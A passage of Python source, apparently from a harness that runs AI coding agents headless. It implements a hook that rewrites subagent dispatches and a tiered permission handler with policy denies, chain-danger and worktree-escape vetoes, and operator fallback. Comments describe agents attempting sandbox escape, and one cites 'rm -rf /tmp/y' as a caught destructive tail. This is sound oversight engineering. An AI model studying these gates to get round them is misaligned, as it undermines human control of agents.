    if not isinstance(model, str):
        return None
    m = model.strip().lower()
    if not m:
        return None
    if "[1m]" in m:
        return _MODEL_WINDOW_1M
    # opus is the large-context session tier with OR without the [1m] suffix
    # (cpp#257 gate secondary note): a plain ``claude-opus-5`` session must not
    # be misclassified so low that a forced ``sonnet`` looks "not smaller".
    if "opus" in m:
        return _MODEL_WINDOW_1M
    if "sonnet" in m or "haiku" in m:
        return _MODEL_WINDOW_DEFAULT
    return None


def _maybe_inherit_session_model(
    tool_input: dict[str, Any],
    config: PilotConfig | None,
) -> dict[str, Any] | None:
    """cpp#257: rewrite a subagent dispatch to inherit the session model when it
    forces a model whose context window is strictly smaller than the session's.

    Returns a NEW ``tool_input`` dict with the ``model`` override removed when a
    rewrite is warranted; returns ``None`` (leave the dispatch untouched) when:

    - there is no ``model`` override (the dispatch already inherits);
    - the requested model can't be classified (never guess);
    - the requested window is the same or larger than the session's;
    - the request is not the known-small failure class AND the session model is
      unknown.

    Fail-safe: when the session model can't be determined, a KNOWN small-window
    override (sonnet / haiku / opus-without-[1m], 200k) is still dropped — the
    pilot's default session model is the large-window one, and a forced small
    window is exactly the cpp#257 failure class.
    """
    requested = tool_input.get("model")
    if not isinstance(requested, str) or not requested.strip():
        return None  # no override → already inherits the session model

    requested_window = _model_context_window(requested)
    if requested_window is None:
        return None  # can't classify the request → never touch

    session_model = config.model if config is not None else None
    session_window = _model_context_window(session_model)

    if session_window is not None:
        # Both known: only rewrite a STRICTLY smaller-window override.
        if requested_window >= session_window:
            return None
    else:
        # Session unknown → fail-safe: only drop a KNOWN small-window override.
        if requested_window > _MODEL_WINDOW_DEFAULT:
            return None

    rewritten = dict(tool_input)
    rewritten.pop("model", None)
    return rewritten


def _force_foreground_dispatch(
    tool_input: dict[str, Any],
) -> dict[str, Any] | None:
    """cpp#267 (fix267b): FORCE ``run_in_background = False`` EXPLICITLY on a
    subagent dispatch so that in headless every dispatch runs in the foreground.

    In headless, a detached background dispatch cannot outlive the session. A
    pilot that dispatches its reviewers with ``run_in_background: true`` and then
    "waits" by yielding its turn ends the session: the SDK emits a
    ``ResultMessage``, claude-pilot closes, and the background reviewers die with
    it — review lost, no PR, ``PIPELINE_INCOMPLETE`` (founding incident
    ``624656b1``: 8 background reviewers, ``[done] Success | 113 turns``). In an
    interactive session the turn is re-woken by the agents' completion
    notification; in headless nothing wakes the pilot, so "dispatch-then-yield"
    is lethal. The prompt-level prohibition in ``ce-code-review`` does not hold —
    the correction belongs at the substrate.

    WHY FORCE, NOT STRIP (cpp#269 was inoperant). In the embedded CLI, "Agents
    run in the background BY DEFAULT" and the foreground gate is
    ``run_in_background !== false``. cpp#269 REMOVED the key — but removing the
    key requests the default, which is STILL BACKGROUND, so the lethality
    survived (a 2nd pilot, ``bb9163e1`` / mika#2627, died the same death AFTER
    #269 deployed: its stderr shows the strip firing, yet each ``Agent`` returned
    in 11-26 ms and the session ended "waiting on them"). The key must therefore
    be PRESENT and literally ``False`` — the one value the CLI's ``!== false``
    gate accepts as foreground. An ABSENT key is background too, so it must be
    rewritten, not left alone.

    Forcing the flag to ``False`` makes the dispatch blocking, so it completes
    within the turn and cannot be orphaned by session close. A single assistant
    message that carries several ``Agent`` calls still runs them in PARALLEL (the
    rewrite only removes the detached/polled background mode, not within-message
    concurrency), so the review stays parallel-within-a-message; only the
    dispatch-then-yield death is closed.

    Returns a NEW ``tool_input`` dict with ``run_in_background`` set to literal
    ``False`` whenever the dispatch's current value is anything OTHER than literal
    ``False`` — truthy OR absent, because in the embedded CLI an absent key
    requests the background default. Returns ``None`` (leave the dispatch
    untouched) only when ``run_in_background`` is ALREADY literally ``False``
    (already foreground → no-op).
    """
    if tool_input.get("run_in_background") is False:
        return None  # already explicitly foreground → no rewrite
    rewritten = dict(tool_input)
    rewritten["run_in_background"] = False
    return rewritten


# ── cpp#257 (gate rework): the REACHED placement — a PreToolUse hook ──────────
#
# The first cut of cpp#257 wired the model-inherit rewrite into the
# ``can_use_tool`` handler (below). The MPC gate measured that placement INERT:
# across four deployed pilots, 26 ``Agent`` dispatches all RAN but NONE reached
# ``can_use_tool`` (``[tool:request]`` logged Bash/Edit/Write, zero Agent) —
# subagent dispatch is authorized UPSTREAM of the permission callback (the SDK's
# allowed-tools list / settings), so a guard on ``can_use_tool`` never sees it.
# Same class as cpp#256's cargo commands. See
# docs/solutions/tooling-decisions/harness-runtime-tools-bypass-can-use-tool.md.
#
# The SDK path that an ``Agent``/``Task`` dispatch DOES traverse is the
# ``PreToolUse`` hook: the CLI fires it for every tool call regardless of the
# permission decision, and a hook returning ``updatedInput`` rewrites the
# forwarded tool input. Crucially this hook returns NO ``permissionDecision`` —
# it is independent of admission, so it changes the dispatch's INPUT (drop the
# ``model`` override) without ever changing whether the dispatch is allowed. The
# admission axis (tier1 / policy / egress / lethality) is untouched.
#
# This is the live mechanism; the ``can_use_tool`` branch below is kept only as
# a harmless backstop for any (future) SDK/config where an ``Agent`` dispatch
# WOULD route through the permission callback — it is admission-neutral there too
# (it only ever drops a strictly-smaller ``model`` override and Allows), and it
# no-ops after this hook has already dropped the override.


def create_subagent_model_inherit_hook(
    *,
    config: PilotConfig | None,
    task_id: str | None = None,
) -> HookCallback:
    """cpp#257 + cpp#267: build the ``PreToolUse`` hook that rewrites an
    ``Agent``/``Task`` dispatch on the reached SDK path.

    Two admission-neutral rewrites, each independently auditable and able to
    co-occur on one dispatch:

    * cpp#257/263 — when the dispatch forces a strictly-smaller-context-window
      ``model`` than the session's, drop the ``model`` override so it inherits the
      session model (``review_degraded`` reason ``agent_dispatch_model_inherit``).
    * cpp#267 (fix267b) — FORCE ``run_in_background = False`` explicitly whenever
      the dispatch's value is anything other than literal ``False`` (truthy OR
      absent) so that in headless the dispatch runs foreground and cannot be
      orphaned by session close (``review_degraded`` reason
      ``agent_dispatch_forced_foreground``). A detached background dispatch cannot
      outlive a headless session; the reached hook forces it foreground, within-
      message parallelism untouched. cpp#269 STRIPPED the key and was inoperant —
      removing the key requests the CLI's background default (the gate is
      ``run_in_background !== false``), so the key must be present and ``False``.

    Returned callable matches the SDK ``HookCallback`` signature
    ``(input, tool_use_id, context) -> HookJSONOutput``. On a warranted rewrite
    it returns a ``PreToolUse`` hook output carrying ``updatedInput`` (the
    combined result of whichever rewrites applied) and emits one
    ``review_degraded`` audit marker PER rewrite; otherwise it returns ``{}`` (no
    change). It NEVER returns a ``permissionDecision`` — both rewrites are
    independent of the permission decision, so admission is unchanged (MPC gate
    requirement 1).
    """

    async def hook(
        input_data: HookInput,
        tool_use_id: str | None,
        context: HookContext,
    ) -> HookJSONOutput:
        # The hook matcher ("Agent|Task") already scopes this, but re-check the
        # tool name defensively — a shape change must degrade to "no rewrite"
        # rather than touch a tool it should not. ``input_data`` is a PreToolUse
        # payload; read it as a plain mapping (guarded) to stay robust to SDK
        # shape drift.
        payload: dict[str, Any] = dict(input_data) if isinstance(input_data, dict) else {}
        tool_name = payload.get("tool_name")
        if tool_name not in _SUBAGENT_DISPATCH_TOOLS:
            return {}
        tool_input = payload.get("tool_input")
        if not isinstance(tool_input, dict):
            return {}

        # Both rewrites compose into ONE ``updatedInput``. Each fires its own
        # audit event and neither carries a ``permissionDecision``; a single
        # dispatch may trigger both (forced smaller model AND background) and be
        # auditable on both axes.
        rewritten: dict[str, Any] | None = None

        # (1) cpp#257/263 — inherit the session model when a strictly-smaller
        # window is forced.
        model_rewrite = _maybe_inherit_session_model(tool_input, config)
        if model_rewrite is not None:
            rewritten = model_rewrite
            audit.emit(
                "review_degraded",
                {
                    "reason": "agent_dispatch_model_inherit",
                    "placement": "pre_tool_use_hook",
                    "tool_name": tool_name,
                    "requested_model": tool_input.get("model"),
                    "session_model": config.model if config is not None else None,
                    "task_id": task_id,
                },
            )

        # (2) cpp#267 (fix267b) — FORCE ``run_in_background = False`` explicitly so
        # a detached background dispatch cannot outlive a headless session.
        # Removing the key (cpp#269) requested the CLI background default and was
        # inoperant; the key must be present and literally ``False``. Fires when
        # the value is truthy OR absent; no-op only when already ``False``.
        # Compose on top of a model rewrite if one already happened, so both land
        # in one input.
        bg_source = rewritten if rewritten is not None else tool_input
        bg_rewrite = _force_foreground_dispatch(bg_source)
        if bg_rewrite is not None:
            rewritten = bg_rewrite
            audit.emit(
                "review_degraded",
                {
                    "reason": "agent_dispatch_forced_foreground",
                    "placement": "pre_tool_use_hook",
                    "tool_name": tool_name,
                    "task_id": task_id,
                },
            )

        if rewritten is None:
            return {}

        log_tool(str(tool_name), _summarize_input(str(tool_name), rewritten), "AUTO")
        return {
            "hookSpecificOutput": {
                "hookEventName": "PreToolUse",
                "updatedInput": rewritten,
            }
        }

    return hook


def create_permission_handler(
    *,
    config: PilotConfig | None,
    relay: bool,
    verbose: bool,
    cwd: str,
    guardrails: SessionGuardrails | None = None,
    task_id: str | None = None,
    policy_path: Path | None = None,
    interactive: bool = False,
) -> CanUseTool:
    """Build the ``can_use_tool`` callback (Tier 1 → Tier 1.5 → policy → relay
    → interactive fallback).

    ``interactive`` (cpp#69) opts into the operator-driven shell posture. When
    ``True`` *and* stdin is a TTY, a **default** deny — the policy's fail-closed
    "no rule matched, unknown request" verdict (``rule_id is None``) — is
    surfaced to the live operator through the existing interactive fallback
    (:func:`_interactive_fallback`) instead of being auto-refused. Post-cpp#128
    the distinguishing property is "the operator gets a say", not "avoids a
    halt" — a headless default-deny of an ordinary command no longer halts
    either. This
    reuses the one interactive path already in this module; it never adds a
    second permission path, and it never overrides an EXPLICIT decision: rule-
    based denies, deny-with-notify, and the allow-branch safety vetoes
    (chain-danger, destination-escape / control-plane) all stay hard denies the
    operator cannot wave through. Left ``False`` (the default), every existing
    caller — the headless pilot included — keeps its exact behavior.
    """
    # Load policy once at handler creation time (cached for session).
    policy = load_policy(policy_path)
    policy_enabled = os.environ.get("MIKA_PILOT_POLICY_DISABLED", "").strip() != "1"

    # Per-spawn permission-policy mode (mika#1708). Cached at handler creation
    # so a mid-session env-var flip does not race — a rollback flip takes
    # effect on the next dispatch's handler, not mid-session.
    perm_mode = _resolve_perm_mode()
    per_spawn_policy = _load_per_spawn_policy() if perm_mode == PERM_MODE_PER_SPAWN else {}
    audit.emit(
        "perm_policy_mode",
        {
            "mode": perm_mode,
            "policy_size": len(per_spawn_policy) if perm_mode == PERM_MODE_PER_SPAWN else None,
            "task_id": task_id,
        },
    )

    async def handler(
        tool_name: str,
        tool_input: dict[str, Any],
        ctx: ToolPermissionContext,
    ) -> PermissionResult:
        log_tool_request(tool_name, _summarize_input(tool_name, tool_input))

        # Per-spawn Bash evaluator (mika#1708). When enabled, this REPLACES
        # tier1's ``is_safe_bash_command`` for Bash tools only. On allow,
        # skip straight to the Allow return. On deny, emit a rollback audit
        # event and fall through to the classic Tier 2 policy / relay path
        # so the classic evaluator has a chance to weigh in (defense in
        # depth during Phase 1 opt-in — see plan doc).
        if perm_mode == PERM_MODE_PER_SPAWN and tool_name == "Bash":
            command = tool_input.get("command", "")
            if isinstance(command, str) and command.strip():
                ps_result = per_spawn.evaluate(
                    command, initial_cwd=cwd, policy=per_spawn_policy
                )
                if ps_result.allowed:
                    log_tool(
                        tool_name,
                        _summarize_input(tool_name, tool_input),
                        "AUTO",
                    )
                    return _record_decision(
                        PermissionResultAllow(updated_input=tool_input),
                        tool_name=tool_name,
                        rule_id="per-spawn-allow",
                        cwd=cwd,
                        ctx=ctx,
                    )
                audit.emit(
                    "perm_policy_rollback",
                    {
                        "mode": perm_mode,
                        "reason": ps_result.reason,
                        "command_head": command[:120],
                        "spawn_count": len(ps_result.spawns),
                        "task_id": task_id,
                    },
                )
                # Fall through to classic evaluators — they may still allow.

        # Tier 1 fast path
        if is_tier1_auto_approve(tool_name, tool_input, cwd):
            log_tool(tool_name, _summarize_input(tool_name, tool_input), "AUTO")
            return _record_decision(
                PermissionResultAllow(updated_input=tool_input),
                tool_name=tool_name,
                rule_id="tier1-auto-approve",
                cwd=cwd,
                ctx=ctx,
            )

        # Tier 1.5 fast path — deterministic auto-answer (compact-safe)
        auto_answer = try_tier_1_5_auto_answer(tool_name, tool_input)
        if auto_answer is not None:
            log_tool(tool_name, _summarize_input(tool_name, tool_input), "AUTO")
            return _record_decision(
                _map_response(tool_name, tool_input, auto_answer),
                tool_name=tool_name,
                rule_id="tier1.5-auto-answer",
                cwd=cwd,
                ctx=ctx,
            )

        # Tier 2: deterministic policy-file lookup (mika#1192).
        #
        # Denial lethality is decided by `_denial_is_terminal` (cpp#128): a
        # refusal is ALWAYS a refusal — the command is never executed and the
        # audit event fires either way — but only a tier3-dangerous Bash command
        # or a destination veto also aborts the SDK agent loop. Every other
        # refusal comes back to the model as a `tool_result` error it can adapt
        # to. See the doctrine block above `_denial_is_terminal` for the
        # measurement that forced this split and for why cpp#20 joint 2's
        # fabrication counter-reason is carried by the session guardrails
        # instead. When a denial IS terminal, downstream parsers (mika
        # dispatch-lib `_run_claude_pilot`) still see a clean terminal ResultJson
        # with status != "success" via the synthetic-emit guard in agent.py.
        if policy_enabled:
            pd = evaluate(policy, tool_name, tool_input)
            detail = _summarize_input(tool_name, tool_input)
            if pd.decision == "allow":
                # Chained-danger guard (claude-pilot#25): a policy allow rule
                # matches a whole-command regex; veto it if a dangerous tail is
                # chained onto the allowed prefix. The veto stands either way —
                # the command is never executed. Whether it also ends the run is
                # `_denial_is_terminal`'s call (cpp#128): a genuinely dangerous
                # tail (`mkdir x && rm -rf /tmp/y`) is caught by the whole-string
                # tier3 search and halts; a merely un-allowlisted segment
                # (`echo "label"; cmd`, `for … do … done`) is refused and the run
                # continues.
                if not _bash_allow_is_chain_safe(policy, tool_name, tool_input, cwd):
                    veto_reason = (
                        f"policy allow ({pd.rule_id}) vetoed — command chains a "
                        "tier3-dangerous or command-substitution tail onto the "
                        "allowed prefix"
                    )
                    # cpp#151 B0: ONE lethality computation, three consumers
                    # (the log line, the SDK result, the audit event + session
                    # marker). Calling `_denial_is_terminal` separately per
                    # consumer would let them drift on a future edit.
                    chain_terminal = _denial_is_terminal(tool_name, tool_input, cwd)
                    # cpp#262: name the chain-unsafe segment + carry the command
                    # hash on the log line. Read-only diagnostic — the decision
                    # above (`chain_terminal`, the veto) is already taken.
                    _disp, _diag = _bash_deny_log_fields(
                        policy, tool_name, tool_input, cwd, detail
                    )
                    log_policy_deny(
                        tool_name, _disp, pd.rule_id, terminal=chain_terminal, **_diag
                    )
                    if guardrails is not None:
                        guardrails.note_policy_deny(
                            f"{tool_name}: {detail}", terminal=chain_terminal
                        )
                    return _record_decision(
                        PermissionResultDeny(
                            message=veto_reason,
                            interrupt=chain_terminal,
                        ),
                        tool_name=tool_name,
                        rule_id=f"{pd.rule_id}:chain-veto",
                        cwd=cwd,
                        ctx=ctx,
                    )
                # Destination validation for write-capable structural rules:
                # worktree containment (cpp#38) + control-plane denylist (cpp#42).
                # Runs here because it needs the worktree root (`cwd`), which the
                # string-only policy guard does not carry.
                #
                # THE EXCEPTION (cpp#128, amended by cpp#323): a destination
                # veto that leaves the worktree is the one denial class this
                # site keeps terminal on its own authority. A destination
                # outside the worktree, or one that cannot be PROVEN contained
                # (`..`, a symlink out, an unresolved `$`/`~` root, an
                # unparseable operand, a `mv` whose source escapes), means the
                # pilot tried to leave its sandbox in intent — a containment
                # breach, not a refused idiom. There is nothing for the model
                # to adapt to, and it halts.
                #
                # cpp#323 (form A, operator decision of 2026-12-01, lethality
                # only): a veto whose EVERY vetoed destination is contained in
                # the worktree and lies on the control plane (cpp#42 list) does
                # not leave the sandbox: it stays REFUSED, with the same cpp#42
                # message, and the session goes on. Two pilots died here while
                # copying their own `dispatch-lib.sh` back from
                # `.pilot-scratch/`. The frontier is decided over all segments
                # by `_dest_veto_is_contained_control_plane_only`, never on the
                # text of `dest_veto` (the FIRST reason: the control plane's on
                # `cp a .claude/x && cp b esc/y`). Nothing new is admitted; the
                # cpp#42 list and its ratified exceptions are unchanged.
                if tool_name == "Bash":
                    dest_veto = _destination_veto_reason(
                        tool_input.get("command", ""), cwd, rule_id=pd.rule_id
                    )
                    if dest_veto is not None:
                        # cpp#151 B0: ONE lethality computation, three
                        # consumers (log, SDK result, session marker). Terminal
                        # unless BOTH the cpp#323 frontier spares the veto AND
                        # `_denial_is_terminal` (which ends on the same frontier)
                        # finds no other lethal cause; a terminal verdict arms
                        # `terminal_policy_deny`, which VETOES the cpp#151
                        # resume for the rest of the run. A survivable one arms
                        # the survivable marker and spends the cpp#151 resume
                        # budget like every other survivable refusal.
                        dest_terminal = not _dest_veto_is_contained_control_plane_only(
                            tool_input.get("command", ""),
                            cwd,
                            for_lethality=False,
                            rule_id=pd.rule_id,
                        ) or _denial_is_terminal(tool_name, tool_input, cwd)
                        # cpp#262: name the destination-vetoed segment + hash.
                        _disp, _diag = _bash_deny_log_fields(
                            policy, tool_name, tool_input, cwd, detail
                        )
                        log_policy_deny(
                            tool_name, _disp, pd.rule_id, terminal=dest_terminal, **_diag
                        )
                        if guardrails is not None:
                            guardrails.note_policy_deny(
                                f"{tool_name}: {detail}", terminal=dest_terminal
                            )
                        return _record_decision(
                            PermissionResultDeny(
                                message=dest_veto, interrupt=dest_terminal
                            ),
                            tool_name=tool_name,
                            rule_id=f"{pd.rule_id}:destination-veto",
                            cwd=cwd,
                            ctx=ctx,
                        )
                log_policy_allow(tool_name, detail, pd.rule_id)
                return _record_decision(
                    PermissionResultAllow(updated_input=tool_input),
                    tool_name=tool_name,
                    rule_id=pd.rule_id or "policy-default",
                    cwd=cwd,
                    ctx=ctx,
                )
            if pd.decision == "deny":
                # cpp#69 interactive shell: when an operator is live-driving at
                # a TTY, surface a DEFAULT deny (rule_id is None — no rule
                # matched, the "unknown, ask a human" case) to them via the
                # existing interactive fallback rather than auto-refusing.
                # Explicit rule-based denies (rule_id set) are never
                # handed to the operator — they stand as refusals, and halt only
                # when `_denial_is_terminal` says so (cpp#128).
                # TTY-gated so a piped / non-interactive shell keeps the
                # fail-closed default-deny posture.
                if interactive and pd.rule_id is None and sys.stdin.isatty():
                    fb_result = await _interactive_fallback(tool_name, tool_input)
                    return _record_decision(
                        fb_result,
                        tool_name=tool_name,
                        rule_id="interactive-operator",
                        cwd=cwd,
                        ctx=ctx,
                    )
                deny_terminal = _denial_is_terminal(tool_name, tool_input, cwd)
                # cpp#201 AC1: a SURVIVABLE destination-veto deny (the new
                # class this ticket creates — see `_denial_is_terminal`) gets
                # a message the pilot can actually act on, instead of the
                # generic `pd.reason` ("no matching policy rule — denied by
                # default"), which names no destination and gives it nothing
                # to adapt. Reuses `_destination_veto_reason`'s existing
                # reason string VERBATIM (the task's own preference) rather
                # than inventing new wording — the same string a REFUSAL
                # caller already gets, just surfaced here too.
                #
                # Scoped tightly so nothing else changes: only Bash, only
                # when the command is ALREADY known non-terminal, and only
                # when `_destination_veto_reason` (the REFUSAL-facing
                # default, `for_lethality=False`) actually has something to
                # say. Before cpp#201, "non-terminal AND destination-veto
                # non-None" was unreachable — every destination veto was
                # unconditionally terminal — so this branch cannot affect any
                # pre-existing deny's message; it only ever fires for the
                # exact class cpp#201 makes survivable.
                #
                # cpp#323: that "unreachable before" no longer holds — a veto
                # spared by the cpp#323 frontier is non-terminal too. Before
                # cpp#323 it was terminal and carried `pd.reason`, so it keeps
                # `pd.reason` (AC1: same reason as today). Hence the extra guard.
                deny_message = pd.reason
                if tool_name == "Bash" and not deny_terminal:
                    _cmd = tool_input.get("command")
                    if isinstance(_cmd, str):
                        _veto_reason = _destination_veto_reason(_cmd, cwd)
                        if _veto_reason is not None and not _is_cpp323_survivable_veto(
                            _cmd, cwd
                        ):
                            deny_message = _veto_reason
                # cpp#317 AC2: a DEFAULT deny of a local gate written in a
                # refused form names the admitted form. Text only — the
                # decision and `deny_terminal` are already settled above, an
                # explicit rule keeps its own message, and the cpp#201 message
                # keeps precedence.
                if (
                    tool_name == "Bash"
                    and pd.rule_id is None
                    and deny_message == pd.reason
                ):
                    _cmd = tool_input.get("command")
                    if isinstance(_cmd, str):
                        _gate_hint = local_gate_deny_hint(_cmd)
                        if _gate_hint is not None:
                            deny_message = f"{pd.reason} — {_gate_hint}"
                # cpp#262: name the refused segment + hash on the deny line.
                _disp, _diag = _bash_deny_log_fields(
                    policy, tool_name, tool_input, cwd, detail
                )
                log_policy_deny(
                    tool_name, _disp, pd.rule_id, terminal=deny_terminal, **_diag
                )
                # cpp#151 B0/B1: mark the session when — and only when — the
                # refusal is survivable. This is the site the ticket's eight
                # dead sessions came through: a read-only composed command
                # refused under `bash-grep`, non-terminal by
                # `_denial_is_terminal`, and yet followed by an
                # `error_during_execution`. The marker is what lets agent.py
                # name that shape at exit (AC2) and offer it one resume (AC1).
                if guardrails is not None:
                    guardrails.note_policy_deny(
                        f"{tool_name}: {detail}", terminal=deny_terminal
                    )
                # cpp#144: an AskUserQuestion refused here is the ordinary
                # headless-pilot shape — the policy default-denies it (nobody
                # is present to answer) and, being non-Bash, the refusal is
                # non-terminal (`_denial_is_terminal` below): the run
                # continues. Mark the session so agent.py can tell a genuine
                # success apart from one that only continued because the
                # model rendered the same question as text instead of
                # accepting the refusal (cpp#144 body).
                if tool_name == "AskUserQuestion" and guardrails is not None:
                    guardrails.note_operator_question_denied(detail)
                return _record_decision(
                    PermissionResultDeny(
                        message=deny_message,
                        interrupt=deny_terminal,
                    ),
                    tool_name=tool_name,
                    rule_id=pd.rule_id or "policy-default",
                    cwd=cwd,
                    ctx=ctx,
                )
            # Wire-format `escalate` = deny-with-notify: best-effort operator
            # notify + halt the pilot loop. Wire keyword preserved for
            # back-compat with existing operator overlays; runtime semantics
            # post-cpp#20 joint 2 are identical to `deny` plus the notify
            # side-effect (cpp#21 rename is source-only).
            #
            # UNCHANGED by cpp#128, deliberately. `escalate` means "put a human
            # in the loop", so continuing past it defeats its only purpose, and
            # it is outside the class cpp#128 measured (all 11 killed sessions
            # logged `[policy:deny]`, none `[policy:deny_with_notify]`). It also
            # has no dedup or rate limit — `_fire_notify` spawns a detached
            # `mika notify` per call — so making it non-terminal would turn a
            # retry loop into an operator-notification flood on the very channel
            # that compensates for non-lethal denials elsewhere.
            # cpp#262: Bash escalate gets the same one-line segment/hash fields.
            _disp, _diag = _bash_deny_log_fields(
                policy, tool_name, tool_input, cwd, detail
            )
            log_policy_deny_with_notify(tool_name, _disp, pd.rule_id, **_diag)
            # cpp#151 B0: terminal by design (unchanged by cpp#128 — an escalate
            # exists to put a human in the loop). Recorded on the wire, and arms
            # `terminal_policy_deny` so no resume is offered for the rest of the
            # run — resuming past an escalate would defeat its only purpose.
            if guardrails is not None:
                guardrails.note_policy_deny(f"{tool_name}: {detail}", terminal=True)
            _fire_notify(tool_name, detail, pd.reason)
            return _record_decision(
                PermissionResultDeny(message=pd.reason, interrupt=True),
                tool_name=tool_name,
                rule_id=pd.rule_id or "policy-default",
                cwd=cwd,
                ctx=ctx,
            )

        # TODO(mika#1193 Phase C): remove relay block below once policy has soaked >= 7 days.
        # The relay path is only reachable when MIKA_PILOT_POLICY_DISABLED=1 (emergency rollback).

        # No relay → interactive fallback
        if not relay or config is None:
            fb_result = await _interactive_fallback(tool_name, tool_input)
            return _record_decision(
                fb_result,
                tool_name=tool_name,
                rule_id="interactive-fallback",
                cwd=cwd,
                ctx=ctx,
            )

        event = PilotEvent(
            type="question" if tool_name == "AskUserQuestion" else "permission",
            tool_name=tool_name,
            tool_input=tool_input,
            tool_use_id=ctx.tool_use_id or "",
            agent_id=ctx.agent_id,
            # cpp#56: additive ToolPermissionContext enrichment. getattr-guarded
            # so an SDK minor lacking a field yields None instead of crashing.
            decision_reason=getattr(ctx, "decision_reason", None),
            blocked_path=getattr(ctx, "blocked_path", None),
            title=getattr(ctx, "title", None),
            display_name=getattr(ctx, "display_name", None),
            description=getattr(ctx, "description", None),
        )

        log_relay_send(tool_name)
        if guardrails is not None:
            guardrails.pause_idle_timer()

        try:
            start = time.monotonic()
            try:
                response = await invoke_command(config, event, verbose, task_id)
                latency_ms = int((time.monotonic() - start) * 1000)
                log_relay_recv(tool_name, response.action, latency_ms)
                return _record_decision(
                    _map_response(tool_name, tool_input, response),
                    tool_name=tool_name,
                    rule_id=f"relay-{response.action}",
                    cwd=cwd,
                    ctx=ctx,
                )
            except TransportError as err:
                latency_ms = int((time.monotonic() - start) * 1000)
                log_relay_recv(tool_name, "error", latency_ms)
                log_retry(f"{err} — retrying with error feedback")

                retry_event = event.model_copy(
                    update={
                        "error": (
                            f"Previous response was malformed: {err}. "
                            'Expected JSON: {"action": "allow"} or {"action": "deny"} '
                            'or {"action": "answer", "answers": {"question": "answer"}}'
                        )
                    }
                )

                start = time.monotonic()
                try:
                    response = await invoke_command(config, retry_event, verbose, task_id)
                    latency_ms = int((time.monotonic() - start) * 1000)
                    log_relay_recv(tool_name, response.action, latency_ms)
                    # cpp#111 D8-2 Transition 3: tool-call recovery. Fires
                    # only when the bounded retry succeeded — the first-try
                    # TransportError was recovered without escalating to the
                    # interactive fallback. Fire-and-forget; a cm outage
                    # never masks the successful recovery.
                    emit_heartbeat(
                        "recovery:tool",
                        meta={"tool": tool_name, "action": response.action},
                    )
                    return _record_decision(
                        _map_response(tool_name, tool_input, response),
                        tool_name=tool_name,
                        rule_id=f"relay-retry-{response.action}",
                        cwd=cwd,
                        ctx=ctx,
                    )
                except TransportError as retry_err:
                    latency_ms = int((time.monotonic() - start) * 1000)
                    log_relay_recv(tool_name, "error", latency_ms)
                    log_fallback(str(retry_err))
                    fb_result = await _interactive_fallback(tool_name, tool_input)
                    return _record_decision(
                        fb_result,
                        tool_name=tool_name,
                        rule_id="relay-fallback-interactive",
                        cwd=cwd,
                        ctx=ctx,
                    )
        finally:
            if guardrails is not None:
                guardrails.resume_idle_timer()

    return handler


def _map_response(
    tool_name: str,
    original_input: dict[str, Any],
    response: PilotResponse,
) -> PermissionResult:
    if isinstance(response, PilotResponseAllow):
        log_tool(tool_name, _summarize_input(tool_name, original_input), "ALLOW")
        return PermissionResultAllow(updated_input=original_input)

    if isinstance(response, PilotResponseDeny):
        log_denied(tool_name, _summarize_input(tool_name, original_input))
        return PermissionResultDeny(
            message=response.message or "Denied by external agent",
            interrupt=False,
        )

    assert isinstance(response, PilotResponseAnswer)
    first_q = next(iter(response.answers.keys()), "")
    first_a = next(iter(response.answers.values()), "")
    log_question(first_q, first_a)
    return PermissionResultAllow(
        updated_input={
            "questions": original_input.get("questions"),
            "answers": response.answers,
        }
    )


# ── Tier 1.5: deterministic compact-safe auto-answer ─────────────────────────
#
# Mirrors mika/skills/bundled/permission-policy/system_prompt.md TIER 1.5
# (lines 31-32): /ce:compound Phase 0 prompts choose between "full compound"
# and "compact-safe"; headless sessions always pick "compact-safe" (see #79).
# Ported into claude-pilot as a deterministic short-circuit so the LLM-backed
# relay is never invoked for this class of question (mika#1191 Phase A).

_COMPACT_SAFE_RE = re.compile(r"\bcompact-safe\b", re.IGNORECASE)


def try_tier_1_5_auto_answer(
    tool_name: str,
    tool_input: dict[str, Any],
) -> PilotResponseAnswer | None:
    """Auto-answer compact-safe compaction-mode questions without relay.

    Returns a `PilotResponseAnswer` selecting "compact-safe" when EVERY
    question in the tool_input contains the case-insensitive substring
    `"compact-safe"`. Returns `None` for any other tool call or any
    AskUserQuestion that includes a non-matching sibling question — those
    fall through to the relay for normal handling.
    """
    if tool_name != "AskUserQuestion":
        return None

    questions = tool_input.get("questions")
    if not isinstance(questions, list) or not questions:
        return None

    answers: dict[str, str] = {}
    for q in questions:
        if not isinstance(q, dict):
            return None
        question_text = q.get("question", "")
        if not isinstance(question_text, str) or not _COMPACT_SAFE_RE.search(question_text):
            return None
        answers[question_text] = "compact-safe"

    return PilotResponseAnswer(action="answer", answers=answers)


async def _interactive_fallback(
    tool_name: str,
    tool_input: dict[str, Any],
) -> PermissionResult:
    """Prompt the operator on stderr for a permission or question decision.

    Entry point for both interactive fallback call sites in
    :func:`create_permission_handler`: the "no relay" branch and the
    "relay-exhausted after retry" branch — plus the cpp#69 operator-shell
    default-deny branch (``interactive=True``). Reachability caveat for the
    first two: in the default headless posture (policy enabled, non-interactive)
    the Tier 2 policy block above always returns terminally, so neither of those
    two call sites is exercised — see ``docs/permissions-interactive-fallback.md``.

    TTY-gates on ``sys.stdin.isatty()`` — a non-TTY session (subprocess pipe,
    systemd, CI) auto-denies with ``interrupt=False`` so the SDK surfaces the
    denial to the LLM as a tool_result rather than aborting the loop. Since
    cpp#128 the Tier 2 policy path shares that default; it reserves
    ``interrupt=True`` for a destination veto that leaves the worktree or
    cannot be proven contained (a contained control-plane veto is survivable
    since cpp#323) or a tier3-dangerous Bash command
    (:func:`_denial_is_terminal`).

    Routes ``AskUserQuestion`` to :func:`_interactive_question`; every other
    tool routes to :func:`_interactive_permission`.
    """
    if not sys.stdin.isatty():
        log_denied(tool_name, "non-interactive mode — auto-denied")
        return PermissionResultDeny(
            message="Non-interactive mode: auto-denied", interrupt=False
        )

    if tool_name == "AskUserQuestion":
        return await _interactive_question(tool_input)
    return await _interactive_permission(tool_name, tool_input)


async def _interactive_permission(
    tool_name: str,
    tool_input: dict[str, Any],
) -> PermissionResult:
    """Prompt ``Allow? (y/n):`` on stderr for a non-question tool.

    Allow rule is deliberately permissive: any input whose stripped-lowercase
    form STARTS WITH ``"y"`` maps to Allow — ``y``, ``Y``, ``yes``, ``yep``,
    ``yolo`` all pass. Anything else (``n``, empty, ``no``, whitespace-only,
    garbage) maps to Deny with the literal message ``"Denied by user"``.
    Denial uses ``interrupt=False`` — see :func:`_interactive_fallback`.

    No other affordances: no allow-with-modifications, no deny-with-reason,
    no defer-to-relay. cpp#69 makes this path reachable from the operator shell
    (``create_permission_handler(interactive=True)`` routes a policy default-deny
    here); richer affordances remain future work.
    """
